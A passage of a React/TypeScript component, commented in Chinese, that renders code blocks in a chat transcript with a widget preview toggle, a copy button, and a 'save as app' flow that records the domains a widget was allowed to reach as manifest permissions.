  /** 组件实际访问过（已同意）的域名：存为应用时写进清单的权限声明。 */
  const hosts = useRef(new Set<string>());
  /** 「存为应用」：填名字（name）→ 存好了（saved）。 */
  const [save, setSave] = useState<
    { step: "name"; name: string; busy: boolean; error: string | null } | { step: "saved"; app: AppInfo } | null
  >(null);
  if (open && widget) return <WidgetPending lines={source.split("\n").length} />;
  const doSave = (name: string) => {
    setSave({ step: "name", name, busy: true, error: null });
    appCreate({
      name: name.trim() || t("apps.untitled"),
      description: "",
      source,
      domains: [...hosts.current],
      origin: "widget",
    }).then(
      (app) => {
        // 做出它的上下文都在这个对话里：以后点「修改」默认回到这里接着改
        // （docs/APPS_PRODUCT.md §7.1）。
        if (sessionId) setEditPlace(app.id, sessionId);
        setSave({ step: "saved", app });
      },
      (e: unknown) => setSave({ step: "name", name, busy: false, error: String(e) }),
    );
  };
  // 默认就是预览的（组件、SVG）第一次直接在原位渲染；从源码切过来的，等
  // 组件在后台渲染好再换上 —— 见 WidgetFrame 的 hidden。
  const showFrame = !open && want && (ready || preview);
  return (
    <div className={showFrame ? "codeblock widget-block is-rendered" : "codeblock widget-block"}>
      <div className="codeblock-bar">
        <span className="codeblock-lang">{label}</span>
        <span className="codeblock-actions">
          {open ? null : (
            <button
              type="button"
              className="codeblock-copy"
              aria-pressed={want}
              onClick={() => {
                setWant((v) => !v);
                setKept(true);
              }}
            >
              {want ? t("transcript.widget.showSource") : t("transcript.widget.showPreview")}
            </button>
          )}
          {open || kind !== "html" ? null : (
            <button
              type="button"
              className="codeblock-copy"
              onClick={() => setSave(save ? null : { step: "name", name: guessAppName(source), busy: false, error: null })}
            >
              {t("apps.saveAsApp")}
            </button>
          )}
          <button type="button" className="codeblock-copy" onClick={copy}>
            {copied === "ok" ? (
              <>
                <CopiedCheck />
                {t("common.copied")}
              </>
            ) : copied === "fail" ? (
              t("transcript.md.copyFailed")
            ) : (
              t("common.copy")
            )}
          </button>
        </span>
      </div>
      {save?.step === "name" ? (
        <div className="widget-consent widget-save">
          <span className="widget-consent-text">
            <input
              className="widget-save-name"
              aria-label={t("apps.saveName")}
              value={save.name}
              autoFocus
              disabled={save.busy}
              onChange={(e) => setSave({ ...save, name: e.currentTarget.value })}
              onKeyDown={(e) => {
                if (e.key === "Enter" && !e.nativeEvent.isComposing) doSave(save.name);
                if (e.key === "Escape") setSave(null);
              }}
            />
            {hosts.current.size ? (
              <span className="widget-save-hint">
                {t("apps.saveDomains", { domains: [...hosts.current].join(t("transcript.listSep")) })}
              </span>
            ) : null}
            {save.error ? <span className="widget-save-error">{save.error}</span> : null}
          </span>
          <button type="button" className="run-btn" disabled={save.busy} onClick={() => setSave(null)}>
            {t("common.cancel")}
          </button>
          <button type="button" className="run-btn primary" disabled={save.busy} onClick={() => doSave(save.name)}>
            {t("apps.saveTitle")}
          </button>
        </div>
      ) : save?.step === "saved" ? (
        <div className="widget-consent widget-save">
          <span className="widget-consent-text">{t("apps.saved", { name: save.app.name })}</span>
          <button type="button" className="run-btn primary" onClick={() => emitOpenApp(save.app.id)}>
            {t("apps.open")}
          </button>
        </div>
      ) : null}
      <div className="widget-stack">
        {showFrame ? null : pre}
        {kept && !open ? (
          <WidgetFrame
            kind={kind}
            source={source}
            hidden={!showFrame}
            onMounted={() => setReady(true)}
            onFetchHost={(h) => hosts.current.add(h)}
          />
        ) : null}
      </div>
    </div>
  );
}

/**
 * 「存为应用」的默认名字：组件里第一个标题（或 <title>）的文字，取不到就
 * 用「未命名应用」。用户在输入框里随时能改。
 */
function guessAppName(source: string): string {
  const m = /<(h[1-3]|title)\b[^>]*>([\s\S]*?)<\/\1>/i.exec(source);
  const text = m?.[2]?.replace(/<[^>]+>/g, "").replace(/\s+/g, " ").trim() ?? "";
  return text ? text.slice(0, 40) : t("apps.untitled");
}

/** 从 React 节点树里抠出纯文本。高亮后的代码是嵌套 span，得递归。 */
function extractText(node: React.ReactNode): string {
  if (node == null || typeof node === "boolean") return "";
  if (typeof node === "string" || typeof node === "number") return String(node);
  if (Array.isArray(node)) return node.map(extractText).join("");
  if (typeof node === "object" && "props" in node) {
    return extractText((node.props as { children?: React.ReactNode }).children);
  }
  return "";
}
